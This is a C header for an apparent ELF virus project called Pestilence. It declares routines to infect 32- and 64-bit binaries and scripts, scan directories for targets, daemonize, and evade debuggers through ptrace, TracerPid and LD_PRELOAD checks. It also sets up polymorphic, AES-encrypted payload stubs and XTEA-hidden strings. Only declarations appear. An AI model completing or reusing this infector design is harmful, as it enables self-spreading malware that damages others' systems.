#ifndef FT_PESTILENCE
# define FT_PESTILENCE
# define _GNU_SOURCE

# define PAGE     0x1000
# define ENTRY_N  6
# define KEY_LEN 16
# define AES_ENCRYPT 1
# define AES_DECRYPT -1
# define L 0x100000000

#define JMP_MKR             0xDEADBEEF
#define DELTA_MKR           0x11111111
#define STUB_CODE_LEN_MKR   0x22222222
#define BLOB_SIZE_MKR       0x33333333
#define ORIGIN_LEN_MKR      0x44444444
#define RLE_LEN_MKR         0x66666666
#define KEY_MKR             0x4B45594B
#define IV_MKR              0x49564956
#define SIGN_S               0x73377337
#define SIGN_E               0x37733773

#define PESTILENCE ((uint32_t[]){0x43e3a1ab, 0x978dcb84, 0xe9f64b91, 0x6d73948f, 0x208e12ef, 0x99ed5f81, 0x59fb9039, 0xc1fe5e45, 0xfe809f4f, 0x22a1bf74, 0xfee64cdd, 0x98a71ad7, 0xe021b8c5, 0xa3a8383f})
#define B 0x72c28334

# include <stdio.h>
# include <stdlib.h>
# include <string.h>
# include <stdint.h>
# include <fcntl.h>
# include <unistd.h>
# include <sys/syscall.h>
# include <sys/mman.h>
# include <sys/stat.h>
# include <sys/types.h>
# include <elf.h>
# include <stdbool.h>
# include <dirent.h>
# include <sys/ptrace.h>

typedef enum e_arch
{
    UNKNOWN_ARCH,
    ARCH64,
    ARCH32,
    ARCHSH
} t_arch;

typedef struct s_binary
{
    unsigned char   *buffer;
    off_t           file_size;
    t_arch          arch;
}   t_binary;

typedef struct s_derived_key
{
    uint8_t*        key;
    uint8_t*        iv;
}   t_derived_key;

typedef struct s_pestilence
{
    t_binary*       binary;
    t_derived_key   DK;
	uint64_t        entry;
    size_t          entry_off;
    int             ptnote_pos;
    size_t          payload_offset;
    uint64_t        payload_va;
    uint8_t*        payload;
    size_t          payload_size;
    uint64_t        text_va;
    size_t          text_off;
    size_t          text_size;
    uint8_t*        original_entry;
    uint8_t*        target_file;           // output image (allocated)
    size_t          target_size;
    uint8_t         *blob;          // compressed executable segment
    size_t          blob_size;
    size_t          origin_len;     // executable segment's p_filesz
    uint64_t        seg_vaddr;      // executable segment's p_vaddr
    size_t          seg_offset;     // executable segment's p_offset
    int             seg_idx;        // executable segment's index
    size_t          cut_size;       // cut bytes (PAGE multiple)
    bool            compress;
}   t_pestilence;

void          *ft_memcpy(void *dest, const void *src, size_t n);
int           ft_memcmp(const void *str1, const void *str2, size_t n);
void          *ft_memset(void *str, int c, size_t n);
int           ft_strcmp(const char *s1, const char *s2);
bool          elf64_parser(t_pestilence *p);
bool          elf32_parser(t_pestilence *p);
uint8_t       *read_file(const char *path, size_t *size_out);
void          free_binary(t_binary *binary);
int           free_packer(t_pestilence *p, int ret);
bool          check_file_arch(t_binary *binary);
void          open_binary_in_memory(const char *binary_file, t_binary *binary);
void          *ft_calloc(size_t nb, size_t mem);
int           infects_64(t_binary *binary, char *full_path);
int           infects_32(t_binary *binary, char *full_path);
bool          build_stub(t_pestilence *p, const unsigned char *stub, size_t stub_len);
bool          build_stub_poly(t_pestilence *p, const unsigned char *stub, size_t stub_len);
int           file_handler(char *path, bool recursive, const char* argv);
char          *build_path(char *path, char *filename);
void          daemonize(void);
bool          check_process_by_name(const char *name);
bool          check_script_format(t_binary *binary);
int           infects_script(t_binary *binary, char *full_path);
void          decypher(uint32_t v[2]);
char          *decrypt_xtea(size_t size, const uint32_t *src);
bool          check_ptrace(void);
bool          check_tracer_pid(void);
bool          check_ld_preload(void);
int           polymorphy(const char *argv);

void          encrypt(uint8_t* text, size_t len, uint8_t* key, uint8_t* initial_vector);
void          decrypt(uint8_t* cypher, size_t len, uint8_t* key, uint8_t* initial_vector);
int           extract_symbol(const char *obj_path, const char *name, uint8_t **out_bytes, size_t *out_len, size_t *out_sym_off);
uint8_t       *hmac(uint8_t* plain, size_t p_bytes, uint8_t* k, size_t k_bytes, uint8_t* (*H)(uint8_t*,uint64_t), size_t h_bytes, size_t block_size);
uint8_t       *sha256(uint8_t* argv, uint64_t len);
uint8_t       *pbdkf2(uint8_t* password, size_t p_len, uint8_t* salt, size_t c, size_t k_bytes, uint8_t* (*H)(uint8_t*, uint64_t), size_t h_bytes);
double        ft_ceil(double n);
size_t	      ft_veclen(const uint8_t *vec);
uint64_t      ft_urand(void);
uint8_t       *i64tov8(uint64_t stack);
void          copy_buffer(uint32_t* buffer, uint32_t* original, int size);
void          add_buffers(uint32_t* buffer, uint32_t* original, int size);
void          update_buffer(uint32_t* buffer, uint32_t result, int size, int h);
uint64_t      *add_padding(const uint8_t* plain_text, uint64_t* total_len, const uint64_t n_bits, const uint64_t length_field);
t_derived_key genkey();

unsigned char *decompress_rle(const unsigned char *src, const size_t src_len, size_t *out_len);
unsigned char *compress_rle(const unsigned char *src, const size_t src_len, size_t *out_len);
#endif